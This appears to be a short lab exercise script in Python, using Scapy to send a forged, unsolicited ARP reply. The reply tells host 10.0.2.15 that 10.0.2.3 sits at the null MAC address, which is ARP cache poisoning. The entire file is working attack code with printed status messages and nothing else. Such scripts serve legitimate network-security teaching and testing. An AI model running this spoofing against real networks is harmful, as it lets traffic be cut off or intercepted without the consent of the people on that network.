from scapy.all import*

ether = Ether(dst="08:00:27:82:97:d5")

arp = ARP(
	op=2,
	psrc="10.0.2.3",
	hwsrc="00:00:00:00:00:00",
	pdst="10.0.2.15",
	hwdst="08:00:27:82:97:d5")

print("\n======================================")
print("Generating unsolicited ARP reply...")
print("	psrc=10.0.2.3")
print("	hwsrc=00:00:00:00:00:00")
print("	pdst=10.0.2.15")
print("	hwdst=08:00:27:82:97:d5")
print("Executing: sendp(ether/arp)...")
sendp(ether/arp)
print("Sent!")
print("======================================\n")
	
